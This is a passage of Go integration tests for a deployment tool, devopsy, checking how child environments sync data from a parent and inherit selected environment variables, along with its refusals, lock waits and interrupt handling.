	prod := filepath.Join(s.root, "shop", "prod", "current")
	for _, flag := range []string{"--sync-exec", "--sync-push"} {
		cmd := exec.Command(binary, flag, "ps")
		cmd.Dir = prod
		cmd.Env = s.env
		if out, err := cmd.CombinedOutput(); err == nil || !strings.Contains(string(out), "only runs in a sync's push") {
			t.Errorf("%s outside a push: %v\n%s", flag, err, out)
		}
	}
	// An import into a service the child does not copy as custom refuses.
	cmd := exec.Command(binary, "--sync-services", "import", "app")
	cmd.Dir = prod
	cmd.Env = append(append([]string{}, s.env...), "PWD="+prod)
	if out, err := cmd.CombinedOutput(); err == nil || !strings.Contains(string(out), "the child's app is not labeled devopsy.data.copy=custom") {
		t.Errorf("import of an rsync service: %v\n%s", err, out)
	}
}

// What --sync refuses before anything starts.
func TestSyncGuards(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	// A parent that cannot be resolved only fails what syncs.
	bad := []string{"DEVOPSY_SERVER_PROD=bad:host"}
	for _, args := range [][]string{{"@dev", "--sync", "--yes"}, {"@dev", "--release"}} {
		if out, code := s.run(bad, args...); code == 0 || !strings.Contains(out, `environment dev: parent prod: server "bad:host"`) || s.current("dev") != "" {
			t.Errorf("%v, unresolved parent (%d):\n%s", args, code, out)
		}
	}
	if out, code := s.run(bad, "@dev", "--release-no-sync"); code != 0 || s.current("dev") == "" {
		t.Errorf("--release-no-sync, unresolved parent (%d):\n%s", code, out)
	}
	if out, code := s.run(bad, "@dev", "show"); code != 0 || !strings.Contains(out, "show project=shop-dev") {
		t.Errorf("a command, unresolved parent (%d):\n%s", code, out)
	}
	if err := os.RemoveAll(filepath.Join(s.root, "shop", "dev")); err != nil {
		t.Fatal(err)
	}
	s.logs()
	if out, code := s.run(nil, "@solo", "--sync", "--yes"); code == 0 || !strings.Contains(out, "@solo is not a child") {
		t.Errorf("not a child (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@solo", "--release-sync"); code == 0 || !strings.Contains(out, "@solo is not a child") {
		t.Errorf("--release-sync, not a child (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code == 0 || !strings.Contains(out, "the parent @devopsy@one:prod (devopsy@one:shop/prod) has no current release") || !strings.Contains(out, "$ devopsy @devopsy@one:prod --release\n") {
		t.Errorf("parent not released (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--release"); code == 0 || !strings.Contains(out, "has no current release") || !strings.Contains(out, "--release-no-sync") {
		t.Errorf("first release, parent not released (%d):\n%s", code, out)
	}
	if _, err := os.Stat(filepath.Join(s.root, "shop", "dev")); !os.IsNotExist(err) {
		t.Errorf("the child was touched: %v", err)
	}
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code == 0 || !strings.Contains(out, "has no current release\ndevopsy: | to fix it, do one of these:\ndevopsy: | 1. release it, which syncs on its own:\ndevopsy: |    $ devopsy @dev --release\ndevopsy: | 2. release it without the data, then sync it:\ndevopsy: |    $ devopsy @dev --release-no-sync\ndevopsy: |    $ devopsy @dev --sync\n") {
		t.Errorf("child not released (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@bare", "--sync", "--yes"); code == 0 || !strings.Contains(out, "environment bare has no release steps") {
		t.Errorf("no run step (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--bogus"); code == 0 || !strings.Contains(out, "usage: devopsy @dev --sync") {
		t.Errorf("usage (%d):\n%s", code, out)
	}
}

// inherit: on the parent names variables its children get from its
// server's files, written at the same level on the child's side, before the
// upload of a first release and before a --sync's copy; never with
// --release-no-sync.
// --inherit refuses a parent whose port DEVOPSY_SSH_COMMAND overrides
// (ssh -G says 22, the parent names 5369) before connecting: it would
// read the variables of whatever answers on port 22.
func TestInheritRefusesParentPortOverridden(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	sessions := filepath.Join(t.TempDir(), "sessions")
	ssh := filepath.Join(t.TempDir(), "ssh")
	// As ssh -p 22 resolves any destination; every session logged, none
	// answered.
	write(t, ssh, "#!/bin/sh\ncase \" $* \" in *\" -G \"*) echo 'hostname one'; echo 'port 22'; exit 0 ;; esac\necho \"$*\" | head -n 1 >> '"+sessions+"'\nexit 1\n", 0o755)
	out, code := s.run([]string{"DEVOPSY_SSH_COMMAND=" + ssh, "DEVOPSY_SERVER_PROD=devopsy@one:5369"}, "@dev", "--inherit")
	got, _ := os.ReadFile(sessions)
	if code == 0 || !strings.Contains(out, `server "devopsy@one:5369" names port 5369, and ssh would connect to 22`) || strings.Contains(string(got), "-p 5369") {
		t.Errorf("--inherit from a parent whose port DEVOPSY_SSH_COMMAND overrides (%d):\n%s\nsessions:\n%s", code, out, got)
	}
}

func TestSyncInherit(t *testing.T) {
	t.Parallel()
	s, host := activitySetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ninstances: true\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [SHARED_KEY, INST_KEY, PROJ_KEY, MISSING_KEY]}\n  dev: {parent: prod}\n", 0o644)
	if out, code := s.run(nil, "@a/prod", "--release", "--yes"); code != 0 {
		t.Fatalf("prod (%d):\n%s", code, out)
	}
	shop := filepath.Join(s.root, "shop")
	write(t, filepath.Join(shop, "a", "prod", "shared", ".env"), "SHARED_KEY=s1\n", 0o600)
	write(t, filepath.Join(shop, "a", ".env"), "INST_KEY='i 1'\n", 0o600)
	write(t, filepath.Join(shop, ".env"), "PROJ_KEY=p1\nSHARED_KEY=lower\n", 0o600)
	childEnv := filepath.Join(shop, "a", "dev", "shared", ".env")
	childInherit := filepath.Join(shop, "a", "dev", "shared", "inherit.env")
	s.logs()

	// A first release, nothing of the child on the server yet, inherits
	// before the upload: every key from the parent's nearest file into the
	// child's shared/inherit.env, whole.
	out, code := s.run(nil, "@a/dev", "--release", "--yes")
	if code != 0 {
		t.Fatalf("first release (%d):\n%s", code, out)
	}
	for _, want := range []string{
		"devopsy: inherited SHARED_KEY, INST_KEY, PROJ_KEY from @devopsy@one:a/prod into @a/dev's shared/inherit.env\n",
		"devopsy: not inherited from @devopsy@one:a/prod:\ndevopsy: | MISSING_KEY: set nowhere on @devopsy@one:a/prod\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q:\n%s", want, out)
		}
	}
	if i, j := strings.Index(out, "devopsy: inherited SHARED_KEY"), strings.Index(out, "devopsy: releasing "); i < 0 || j < i {
		t.Errorf("inherited after the upload:\n%s", out)
	}
	if got := readString(childInherit); got != "SHARED_KEY='s1'\nINST_KEY='i 1'\nPROJ_KEY='p1'\n" {
		t.Errorf("child's inherit.env: %q", got)
	}
	// The child's own shared/.env is untouched and wins; a key set there
	// too is named.
	write(t, childEnv, "OWN=1\nPROJ_KEY=child\n", 0o600)
	if out, code := s.run(nil, "@a/dev", "--inherit"); code != 0 || !strings.Contains(out, "devopsy: warning: @a/dev's own shared .env also sets PROJ_KEY, which wins there\ndevopsy: | to inherit it:\ndevopsy: | $ devopsy @a/dev --vars unset PROJ_KEY\n") {
		t.Errorf("shadowed key (%d):\n%s", code, out)
	}
	if got := readString(childEnv); got != "OWN=1\nPROJ_KEY=child\n" {
		t.Errorf("child's shared/.env changed: %q", got)
	}
	if strings.Contains(out, "s1") || strings.Contains(readString(releaseFile(t, filepath.Join(s.root, "shop", "a", "dev", "current"), remote.LogFile)), "s1") {
		t.Errorf("a value was printed:\n%s", out)
	}
	// The release links it, and devopsy loads it below the child's own
	// .env and above the instance's and project's.
	if _, err := os.Lstat(filepath.Join(shop, "a", "dev", "current", ".devopsy", "inherit.env")); err != nil {
		t.Errorf("inherit.env not linked into the release: %v", err)
	}
	out, code = s.run(nil, "@a/dev", "--env")
	if code != 0 || !strings.Contains(out, "SHARED_KEY='s1'\n") || !strings.Contains(out, "PROJ_KEY='child'\n") || !strings.Contains(out, "INST_KEY='i 1'\n") {
		t.Errorf("effective variables (%d):\n%s", code, out)
	}

	// --release-no-sync inherits nothing.
	write(t, filepath.Join(shop, "a", "prod", "shared", ".env"), "SHARED_KEY=s2\n", 0o600)
	if out, code := s.run(nil, "@a/dev", "--release-no-sync"); code != 0 || strings.Contains(out, "devopsy: inherited") || !strings.Contains(readString(childInherit), "SHARED_KEY='s1'") {
		t.Fatalf("--release-no-sync (%d): %q\n%s", code, readString(childInherit), out)
	}

	// --inherit resyncs the variables alone: no copy, no run step.
	s.logs()
	out, code = s.run(nil, "@a/dev", "--inherit")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "devopsy: inherited SHARED_KEY, INST_KEY, PROJ_KEY from") || !strings.Contains(out, "to apply it now:\ndevopsy: | $ devopsy @a/dev --reload\n") || strings.Contains(out, "deploy in") || strings.Contains(docker, "pause") || !strings.Contains(readString(childInherit), "SHARED_KEY='s2'") {
		t.Fatalf("--inherit (%d): %q\n%s\n%s", code, readString(childInherit), out, docker)
	}
	if out, code := s.run(nil, "@a/prod", "--inherit"); code == 0 || !strings.Contains(out, "is not a child") {
		t.Errorf("--inherit on prod (%d):\n%s", code, out)
	}
	// The parent's read for its child is a line on the parent, naming the child, counted: its
	// first in the hour written.
	reads := 0
	for _, l := range activityLines(t, host) {
		if l.Kind == activity.KindRead && l.What == activity.ReadInherit {
			reads++
			if l.Env != "shop/a/prod" || !strings.HasSuffix(l.Child, ":a/dev") || l.Shown {
				t.Errorf("the parent's read for its child: %+v", l)
			}
		}
	}
	if reads != 1 {
		t.Errorf("%d reads of the parent for its child, want the hour's first", reads)
	}

	// What the parent's current release names decides, never the
	// checkout's: one naming another key of the parent's takes nothing
	// more, and one naming none still inherits the deployed keys.
	config := readString(filepath.Join(s.dot, "config.yaml"))
	write(t, filepath.Join(shop, "a", "prod", "shared", ".env"), "SHARED_KEY=s2\nOTHER_KEY=secret\n", 0o600)
	for _, inherit := range []string{"{inherit: [OTHER_KEY]}", "{}"} {
		write(t, filepath.Join(s.dot, "config.yaml"), strings.Replace(config, "{inherit: [SHARED_KEY, INST_KEY, PROJ_KEY, MISSING_KEY]}", inherit, 1), 0o644)
		if out, code := s.run(nil, "@a/dev", "--inherit"); code != 0 || !strings.Contains(out, "devopsy: inherited SHARED_KEY, INST_KEY, PROJ_KEY from") || readString(childInherit) != "SHARED_KEY='s2'\nINST_KEY='i 1'\nPROJ_KEY='p1'\n" {
			t.Errorf("--inherit, the checkout's prod %s (%d): %q\n%s", inherit, code, readString(childInherit), out)
		}
		// Its activity line names the keys it wrote, never their values.
		if ls := activityLines(t, host); strings.Join(ls[len(ls)-1].Changed, " ") != "SHARED_KEY INST_KEY PROJ_KEY" || ls[len(ls)-1].Kind != activity.KindInherit {
			t.Errorf("--inherit's line: %+v", ls[len(ls)-1])
		}
	}
	write(t, filepath.Join(s.dot, "config.yaml"), config, 0o644)

	// Across servers a re-sync inherits before the holder, into the
	// pending file the sync reads, moved into place once the copy is in:
	// a failed copy leaves the child's file as it was.
	write(t, filepath.Join(shop, "a", "prod", "shared", ".env"), "SHARED_KEY=s3\n", 0o600)
	env := []string{"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}
	s.logs()
	out, code = s.run(env, "@devopsy@two:a/dev", "--sync", "--yes")
	if code != 0 {
		t.Fatalf("--sync (%d):\n%s", code, out)
	}
	if i, j := strings.Index(out, "devopsy: inherited SHARED_KEY, INST_KEY, PROJ_KEY from @devopsy@one:a/prod for @devopsy@two:a/dev's sync (its shared/inherit.env once the copy is in)\n"), strings.Index(out, "syncing into"); i < 0 || j < i {
		t.Errorf("not inherited before the holder:\n%s", out)
	}
	// One write takes the child's lock before the holder does: the
	// inherited variables.
	if docker, _ := s.logs(); strings.Count(docker, "flock -n 9\n") != 2 {
		t.Errorf("the child's lock during a re-sync:\n%s", docker)
	}
	pending := filepath.Join(shop, "a", "dev", ".devopsy-sync.inherit.*")
	if left, _ := filepath.Glob(pending); len(left) > 0 {
		t.Errorf("the pending file stays after a sync")
	}
	if got := readString(childInherit); got != "SHARED_KEY='s3'\nINST_KEY='i 1'\nPROJ_KEY='p1'\n" {
		t.Errorf("child's inherit.env: %q", got)
	}
	write(t, filepath.Join(shop, "a", "prod", "shared", "mnt", "storage", "f"), "x\n", 0o644)
	write(t, filepath.Join(shop, "a", "prod", "shared", ".env"), "SHARED_KEY=s4\n", 0o600)
	if out, code := s.run(append(env, "FAIL_RSYNC=23"), "@devopsy@two:a/dev", "--sync", "--yes"); code == 0 || !strings.Contains(readString(childInherit), "SHARED_KEY='s3'") {
		t.Errorf("failed re-sync (%d): %q\n%s", code, readString(childInherit), out)
	}
	if left, _ := filepath.Glob(pending); len(left) > 0 {
		t.Errorf("the pending file stays after a failed sync: its abort removes it")
	}
}

// A child takes of what its parent passes on only the keys its own release's config takes
// (its parent's inherit: there): a parent's server naming more (its release's inherit:, here
// one released from another config) chooses none, and what the child's release does not take
// is named, never written, by a first release, --inherit and --sync alike; one written into
// its inherit.env anyway sets nothing. A key added to the child's config reaches it once the
// child is released with it.
func TestSyncInheritTakesWhatTheChildNames(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	config := filepath.Join(s.dot, "config.yaml")
	both := "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [KEY, EXTRA]}\n  dev: {parent: prod}\n"
	write(t, config, both, 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "KEY=k\nEXTRA=x\n", 0o600)
	write(t, config, strings.Replace(both, "[KEY, EXTRA]", "[KEY]", 1), 0o644)
	inherited := filepath.Join(s.root, "shop", "dev", "shared", "inherit.env")
	for _, args := range [][]string{{"--release"}, {"--inherit"}, {"--sync", "--yes"}} {
		out, code := s.run(nil, append([]string{"@dev"}, args...)...)
		if code != 0 || readString(inherited) != "KEY='k'\n" || !strings.Contains(out, "devopsy: | EXTRA: not taken by @dev's release (prod's inherit: in its config)\n") {
			t.Fatalf("%s (%d): %q\n%s", strings.Join(args, " "), code, readString(inherited), out)
		}
	}
	write(t, inherited, "KEY='k'\nEXTRA='x'\n", 0o600)
	if out, code := s.run(nil, "@dev", "--env"); code != 0 || !strings.Contains(out, "KEY='k'") || strings.Contains(out, "EXTRA") {
		t.Errorf("--env with a key the release does not take in inherit.env (%d):\n%s", code, out)
	}
	// Named in the child's config, it reaches the child once the child is released with it.
	write(t, config, both, 0o644)
	if out, code := s.run(nil, "@dev", "--inherit"); code != 0 || strings.Contains(readString(inherited), "EXTRA") {
		t.Fatalf("--inherit before the child's release (%d): %q\n%s", code, readString(inherited), out)
	}
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("--release-no-sync (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--inherit"); code != 0 || readString(inherited) != "KEY='k'\nEXTRA='x'\n" {
		t.Errorf("--inherit after the child's release (%d): %q\n%s", code, readString(inherited), out)
	}
}

// When the child's server cannot say what its current release takes (its devopsy
// --release-inherit takes fails), --inherit and --sync fail and leave the child's inherit.env
// as it was, never taken for a release that takes nothing.
func TestInheritTakesReadFailureKeepsInheritEnv(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [KEY]}\n  dev: {parent: prod}\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "KEY=k\n", 0o600)
	inherited := filepath.Join(s.root, "shop", "dev", "shared", "inherit.env")
	if out, code := s.run(nil, "@dev", "--release"); code != 0 || readString(inherited) != "KEY='k'\n" {
		t.Fatalf("dev's first release (%d): %q\n%s", code, readString(inherited), out)
	}
	// The server's devopsy fails that one call (cut off, out of memory, a config it refuses),
	// saying so as it would, proven.
	replaceFake(t, filepath.Join(filepath.Dir(s.root), "bin", "devopsy"), "#!/bin/sh\nif [ \"${1:-}\" = --release-inherit ] && [ \"${2:-}\" = takes ]; then '"+binary+"' "+remote.SayFlag+" error 'cut off'; exit 1; fi\nexec '"+binary+"' \"$@\"\n")
	for _, args := range [][]string{{"--inherit"}, {"--sync", "--yes"}} {
		write(t, inherited, "KEY='k'\n", 0o600)
		out, code := s.run(nil, append([]string{"@dev"}, args...)...)
		if code == 0 || readString(inherited) != "KEY='k'\n" {
			t.Errorf("%s when the child's server cannot read what its release takes (%d): inherit.env %q\n%s", strings.Join(args, " "), code, readString(inherited), out)
		}
	}
}

// A key the child's release takes and the parent's release does not pass on is named however
// little the parent passes on, nothing included: a first release, --sync and --inherit learn
// what the child takes from their write, which runs whatever the parent passes on.
func TestSyncNamesWhatTheChildTakesFromAParentPassingNothing(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	config := filepath.Join(s.dot, "config.yaml")
	named := "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [KEY]}\n  dev: {parent: prod}\n"
	// prod is released passing nothing on; dev's release then takes KEY from it.
	write(t, config, strings.Replace(named, "{inherit: [KEY]}", "{}", 1), 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "KEY=k\n", 0o600)
	write(t, config, named, 0o644)
	for _, args := range [][]string{{"--release"}, {"--sync", "--yes"}, {"--inherit"}} {
		out, code := s.run(nil, append([]string{"@dev"}, args...)...)
		if code != 0 {
			t.Fatalf("%s (%d):\n%s", strings.Join(args, " "), code, out)
		}
		if !strings.Contains(out, "devopsy: | KEY: not passed on by @devopsy@one:prod's current release (its inherit:)\n") {
			t.Errorf("%s names no key dev's release takes and prod's does not pass on:\n%s", strings.Join(args, " "), out)
		}
	}
}

// A release takes from its parent by the config it carries, its config.yaml: a
// config.local.yaml, which never leaves the operator, changes nothing of what its first
// inherit.env holds, as it changes nothing of what its loader reads.
func TestReleaseTakesByTheConfigItCarries(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [KEY, EXTRA]}\n  dev: {parent: prod}\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "KEY=k\nEXTRA=x\n", 0o600)
	write(t, filepath.Join(s.dot, "config.local.yaml"), "environments:\n  prod: {inherit: [KEY]}\n", 0o644)
	out, code := s.run(nil, "@dev", "--release")
	if code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	if got := readString(filepath.Join(s.root, "shop", "dev", "shared", "inherit.env")); got != "KEY='k'\nEXTRA='x'\n" {
		t.Errorf("dev's first release, whose config.yaml takes KEY and EXTRA: %q\n%s", got, out)
	}
}

// A value no process environment can hold (over 128 KiB with its name, or holding a NUL) is
// refused by name before anything is written: in the child it would fail every command that
// runs with its variables, the loader's exec of docker first.
func TestInheritRefusesAValueNoEnvironmentHolds(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [KEY, BIG]}\n  dev: {parent: prod}\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "KEY=k\n", 0o600)
	inherited := filepath.Join(s.root, "shop", "dev", "shared", "inherit.env")
	if out, code := s.run(nil, "@dev", "--release"); code != 0 || readString(inherited) != "KEY='k'\n" {
		t.Fatalf("dev's first release (%d): %q\n%s", code, readString(inherited), out)
	}
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "KEY=other\nBIG="+strings.Repeat("x", 128*1024)+"\n", 0o600)
	out, code := s.run(nil, "@dev", "--inherit")
	if code == 0 || !strings.Contains(out, "BIG") || !strings.Contains(out, "128 KiB") || readString(inherited) != "KEY='k'\n" {
		t.Errorf("--inherit of a value over 128 KiB (%d): %q\n%s", code, readString(inherited), out[:min(len(out), 2000)])
	}
	if err := inheritable("KEY", "a\x00b"); err == nil || !strings.Contains(err.Error(), "KEY") || !strings.Contains(err.Error(), "NUL") {
		t.Errorf("a value with a NUL: %v", err)
	}
	if err := inheritable("KEY", strings.Repeat("x", 1000)); err != nil {
		t.Errorf("a value of 1000 bytes: %v", err)
	}
}

// --sync into a child never released is refused before anything is made on its server, as one
// error: the write of what it inherits, a sync's first session on the child, checks the
// child's current release before it takes the lock, which never makes the directory.
func TestSyncIntoAChildNeverReleasedLeavesNothing(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	if code == 0 || !strings.Contains(out, "has no current release") {
		t.Fatalf("--sync into a child never released (%d):\n%s", code, out)
	}
	if _, err := os.Stat(filepath.Join(s.root, "shop", "dev")); !os.IsNotExist(err) {
		left, _ := filepath.Glob(filepath.Join(s.root, "shop", "dev", "*"))
		t.Errorf("--sync into a child never released made its directory on the server (%v), holding %v:\n%s", err, left, out)
	}
	if n := strings.Count(out, "devopsy: error: "); n != 1 {
		t.Errorf("--sync into a child never released says %d errors for one refusal:\n%s", n, out)
	}
}

// A server whose release root is missing refuses a child's first release before anything is
// made there, whether it syncs or not: the write of what the child inherits, which runs
// before the upload and may make the environment's directory, starts with the upload's own
// check of the server (--server-ready).
func TestFirstReleaseThatSyncsRefusesAMissingReleaseRoot(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	tmp := filepath.Dir(s.root)
	// The child's server, two, has its own config: a release root nobody made.
	home2, root2 := filepath.Join(tmp, "home2"), filepath.Join(tmp, "srv2")
	write(t, filepath.Join(home2, "config.yaml"), "releases:\n  root: "+root2+"\n", 0o644)
	shared, err := syncBinOnce()
	if err != nil {
		t.Fatal(err)
	}
	// A session's destination is a word before its script, the last one.
	s.fake("fakessh", "#!/bin/sh\nfor a; do [ -z \"${p+x}\" ] || [ \"$p\" != devopsy@two ] || export DEVOPSY_HOME="+remote.Quote(home2)+"; p=$a; done\n"+
		"exec "+remote.Quote(filepath.Join(shared, "fakessh"))+" \"$@\"\n")
	env := []string{"DEVOPSY_SERVER_PROD=devopsy@one"}
	out, code := s.run(env, "@devopsy@two:dev", "--release-no-sync")
	if _, err := os.Stat(root2); code == 0 || !strings.Contains(out, "is missing: nothing released") || !os.IsNotExist(err) {
		t.Fatalf("a first release that does not sync, the release root missing (%d, the root: %v):\n%s", code, err, out)
	}
	out, code = s.run(env, "@devopsy@two:dev", "--release")
	if code == 0 || !strings.Contains(out, "is missing: nothing released") {
		t.Errorf("a first release that syncs, the release root missing, is not refused for it (%d):\n%s", code, out)
	}
	if _, err := os.Stat(root2); !os.IsNotExist(err) {
		left, _ := filepath.Glob(filepath.Join(root2, "*", "*", "*"))
		t.Errorf("a first release that syncs made the release root the server's setup never made (%v), holding %v", err, left)
	}
}

// Ctrl-C while a --sync waits for the child's release lock, in the write of what it inherits
// (its first session on the child), is taken by devopsy, which says it and ends 130, as every
// gated session's wait (gatedSession).
func TestSyncInterruptWhileItsInheritWriteWaits(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	// The child's release lock held by another session until busy goes, and then not had: the
	// cut write's script ends on its wait, writing nothing while the test's directories go.
	busy := filepath.Join(t.TempDir(), "busy")
	write(t, busy, "", 0o644)
	s.fake("flock", "#!/bin/sh\n"+testfile.Waits+"echo \"flock $*\" >> \"$DOCKER_LOG\"\nif [ -e \"$FAKE_LOCK_BUSY\" ]; then\n  case \"$*\" in\n    '-n 9') exit 1 ;;\n    '-w 600 9') waitGone \"$FAKE_LOCK_BUSY\"; exit 1 ;;\n  esac\nfi\nexit 0\n")
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_LOCK_BUSY="+busy)
	cmd.Stdin = strings.NewReader("")
	var errs bytes.Buffer
	cmd.Stdout, cmd.Stderr = &errs, &errs
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	cmd.WaitDelay = time.Second
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer os.Remove(busy)
	for start := time.Now(); !strings.Contains(errs.String(), "waiting for the release running on"); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the sync never waited for dev's lock:\n%s", errs.String())
		}
	}
	_ = cmd.Process.Signal(syscall.SIGINT)
	done := make(chan struct{})
	go func() { _ = cmd.Wait(); close(done) }()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		os.Remove(busy)
		<-done
	}
	if code := cmd.ProcessState.ExitCode(); code != 130 || !strings.Contains(errs.String(), "interrupted") {
		t.Errorf("Ctrl-C while the sync waits for dev's lock (exit %d, -1 is killed by the signal):\n%s", code, errs.String())
	}
}

// A sync, and a release that syncs, whose wait for the child's release lock gave up with
// nothing changed exits remote.LockGaveUpExit, the code the docs give for "run it again"
// (docs/local.md): the write of what the child inherits, every sync's first wait for that
// lock, keeps its script's code.
func TestSyncWhoseLockWaitGaveUpExitsAsEveryWaitDoes(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	// The child's release lock never comes: flock on fd 9 fails at once, with a wait and without.
	s.fake("flock", "#!/bin/sh\necho \"flock $*\" >> \"$DOCKER_LOG\"\ncase \"$*\" in '-n 9'|'-w 600 9') exit 1 ;; esac\nexit 0\n")
	for _, args := range [][]string{{"--sync", "--yes"}, {"--release-sync", "--yes"}} {
		out, code := s.run(nil, append([]string{"@dev"}, args...)...)
		if !strings.Contains(out, "did not end in 10 minutes") {
			t.Fatalf("%s: the wait for dev's lock did not give up (%d):\n%s", args[0], code, out)
		}
		if code != remote.LockGaveUpExit {
			t.Errorf("%s, its wait for dev's lock given up and nothing changed: exit %d, want %d, a wait that gave up with nothing changed:\n%s", args[0], code, remote.LockGaveUpExit, out)
		}
	}
}

// --sync reruns the run step of what is deployed on the child: the
// release's own config on the server decides, as for a rollback or a
// restart, never the checkout, which may be another branch.
func TestSyncRunStepDeployed(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	// The checkout moves on: dev's run step is another command now, which
	// the deployed release does not have.
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {}\n  dev: {parent: prod, release: other}\n", 0o644)
	write(t, filepath.Join(s.dot, "commands", "other"), "#!/bin/sh\necho \"other in $COMPOSE_PROJECT_NAME\"\n", 0o755)
	s.logs()
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	if code != 0 || !strings.Contains(out, "deploy in shop-dev") || strings.Contains(out, "'devopsy other'") {
		t.Errorf("the run step after a sync (%d), not the deployed release's:\n%s", code, out)
	}
}

// --sync --accept-image, the fix a sync's refusal names, reaches the
// holder's img sync-check with the services named, each once.
func TestSyncAcceptReachesHolder(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	scripts := filepath.Join(t.TempDir(), "scripts")
	if out, code := s.run([]string{"FAKE_SSH_SCRIPTS=" + scripts}, "@dev", "--sync", "--yes", "--accept-image", "db,app", "--accept-image", "db"); code != 0 {
		t.Fatalf("--sync --accept-image (%d):\n%s", code, out)
	}
	holder := ""
	for _, sc := range strings.Split(readString(scripts), "----\n") {
		if strings.Contains(sc, "img sync-check") {
			holder = sc
		}
	}
	if holder == "" {
		t.Fatalf("no holder session:\n%s", readString(scripts))
	}
	// Inside sh -c's quotes: 'db app' quoted again.
	if !strings.Contains(holder, remote.ImagesAcceptEnv+`='\''db app'\''`) {
		t.Errorf("the holder's img sync-check does not get --accept-image's services (%s):\n%s", remote.ImagesAcceptEnv, holder[:min(600, len(holder))])
	}
}

// A rollback takes --accept-image (refused before the data's versions
// came): it reaches the activation's img, whose rollback-target and
// restore check the restored release against its data.
func TestRollbackAcceptReachesServer(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	s.releaseProd(nil)
	scripts := filepath.Join(t.TempDir(), "scripts")
	// The setup's releases have no rollback step: it ends there, after
	// its lenient check (which says only a refusal: img restore says the
	// rest, once).
	if out, _ := s.run([]string{"FAKE_SSH_SCRIPTS=" + scripts}, "@prod", "--rollback", "--accept-image", "db"); !strings.Contains(out, "gives environment prod no rollback run step") {
		t.Fatalf("--rollback --accept-image:\n%s", out)
	}
	activation := ""
	for _, sc := range strings.Split(readString(scripts), "----\n") {
		if strings.Contains(sc, "img_checked rollback-target") {
			activation = sc
		}
	}
	if !strings.Contains(activation, remote.ImagesAcceptEnv+`='\''db'\''`) {
		t.Errorf("the rollback's activation does not get --accept-image's services (%s):\n%s", remote.ImagesAcceptEnv, activation[:min(600, len(activation))])
	}
}

// Interrupted during an export, devopsy ends the push session first, then
// aborts: the export is ended, its spool removed, both sides' stopped
// services come back, nothing is imported and the run step does not run.
func TestSyncInterrupt(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	started := filepath.Join(t.TempDir(), "started")
	caps := filepath.Join(s.dot, "capabilities", "data")
